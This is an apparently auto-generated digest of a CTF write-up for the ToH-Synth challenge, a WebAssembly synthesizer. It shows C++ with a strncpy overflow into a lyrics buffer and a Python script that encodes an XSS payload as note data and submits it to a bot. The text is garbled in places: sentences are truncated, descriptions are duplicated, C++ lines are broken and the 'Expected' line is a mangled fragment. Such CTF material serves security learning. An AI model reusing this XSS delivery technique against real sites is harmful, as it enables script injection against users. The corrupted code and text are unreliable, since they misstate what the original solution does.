# ToH-Synth

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2C645B30E32B707D`
> Repository: TowerofHanoi/ToH-CTF-2025-Challenges
> Original path: web/web-tohsynth/writeup/writeup.md
> Source: https://github.com/TowerofHanoi/ToH-CTF-2025-Challenges/blob/c1e728b67ba618447b38bc69a53f81cfa64cd274/web/web-tohsynth/writeup/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** ToH CTF 2025 Challenges
**Difficulty:** 

## Description

The challenge consists of a web-based synthesizer built with WebAssembly that reproduces audio directly in the browser.

## Concept

The challenge consists of a web-based synthesizer built with WebAssembly that reproduces audio directly in the browser.

## Objective

Reproduce the documented solution for ToH-Synth and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- ADSR Envelope System
- General Approach
- General Approach (command 2)
- Exploitation

## Tools

python, file

## Phases

### analysis: ADSR Envelope System

The envelope controls how a sound's volume evolves over time: Attack time (xa): How quickly a note reaches maximum volume Decay time (xd): Transition from maximum to sustain level Sustain level (ys): Volume maintained while a key is held (0.0-1.0) Release time (xr): Fade-out time after key release Attack level (ya): Custom parameter for maximum attack level Graphically represented: Different envelope settings create different instrument sounds: Fast attack (low xa) and quick release (low xr): Pi

Documented artifact:
Level |
  |     /\
  |    /  \
  |   /    \______ 
  |  /            \
  | /              \
  |/                \
  +-------------------> Time
    |  |  |        |
    xa xd ys       xr

### analysis: General Approach

To discover the vulnerability, we need to inspect the entire codebase. Following the hint related to the recording features, the user can observe that additional debugging is enabled in the browser console. By inspecting the console, the user is able to trace the messages sent to understand how the React web app integrates with the WebAssembly modules. By analyzing the WebAssembly source code you can find within src/cpp folder, with a focus on the added features, it's possible to identify a buff

```cpp
std::string VoiceManager::PlayRecording() {
  char lyrics[111] = "****ski-Bi dibby dib yo da dub dub yo dab dub dub ski-Bi dibby dib yo da dub dub yo dab dub dub*****";
  char loading[27] = "...playing TohSynth song..";
  char songBytes[MAX_RECORDED_KEYS];
  std::string eventLog = "|";
  if (this->keys.size() == 0 || this->isRecording || this->keys.size() != this->recordedKeys || this->offset > 28 || this->offset recordedKeys; i++){
    songBytes[i] = this->keys[i].keyValue - this->keys[i].offset;
    eventLog += "(" + std::to_string(this->keys[i].keyValue) + "," + std::to_string(this->keys[i].offset) + "),";
  }
  strncpy(loading, songBytes, this->recordedKeys); // <-- if songBytes is larger than 27 bytes, you can overflow the loading variable and overwrite the lyrics buffer
  if (!eventLog.empty() && eventLog.back() == ',') {
    eventLog.pop_back();
  }
  return std::string(lyrics + eventLog);
}
```

### analysis: General Approach (command 2)

To discover the vulnerability, we need to inspect the entire codebase. Following the hint related to the recording features, the user can observe that additional debugging is enabled in the browser console. By inspecting the console, the user is able to trace the messages sent to understand how the React web app integrates with the WebAssembly modules. By analyzing the WebAssembly source code you can find within src/cpp folder, with a focus on the added features, it's possible to identify a buff

```cpp
void VoiceManager::UpdateEnvelope(int i, float xa, float xd, float ys, float xr, float ya) {
  envelopes[i] = { xa, xd, ys, xr, ya };
  int xaInt = static_cast(xa);
  int xdInt = static_cast(xd);
  int o = xaInt - xdInt;
  if (o  28) {
    EM_ASM({
      console.error(`Invalid offset value: ${$0}. It should be between -27 and 28.`);
    }, o);
    return;
  } else {
    this->offset = o;
  }
  SetEnvelope(i);
}
```

### exploitation: Exploitation

The attack method involves: 1. Recording a sequence of notes with an initial shift in order to write the XSS payload in the lyrics variable, as shown in the script below 2. Exporting the composition as a .synth file. This can be done by clicking on the Play button 3. Uploading the file to the bot, which performs a GET request with parameters that call the SetSynthData method to populate the keys data structure 4. When the bot clicks Play, the exploit is executed, running the injected code

```python
import requests
import base64

botURL = "http://localhost:3000"
tohSynthURL = "http://localhost:3000"

pipedreamURL = ""
xssPayload = 'A' * 32 + ''

print(f"Payload: {xssPayload}\n")
print(f"Payload Length:{len(xssPayload)}\n")

synthData = ""
for x in xssPayload:
    char_ascii = ord(x)
    found = False
    
    offset = -27
    while offset >= -27 and offset <= 28:
        charCode = char_ascii + offset
        if 60 <= charCode <= 95:
            synthData += f"({charCode},{offset}),"
            found = True
            break
        offset += 1
    
    if not found:
        print(f"Cannot encode '{x}' (ASCII {char_ascii})")
        exit(1)
        
synthData = synthData.rstrip(",")
print(f"SynthData: {synthData}\n")
encoded_synthData = base64.b64encode(synthData.encode()).decode()
print(f"Base64-encoded SynthData: {encoded_synthData}\n")

r = requests.post(f"{botURL}/play", data={
    "url": f"{tohSynthURL}/?synthdata={encoded_synthData}"
})
```

**Expected:** shown in the script below 2.

## Source

- Repository: `TowerofHanoi/ToH-CTF-2025-Challenges`
- Path: `web/web-tohsynth/writeup/writeup.md`
- Commit: `c1e728b67ba618447b38bc69a53f81cfa64cd274`
- URL: https://github.com/TowerofHanoi/ToH-CTF-2025-Challenges/blob/c1e728b67ba618447b38bc69a53f81cfa64cd274/web/web-tohsynth/writeup/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
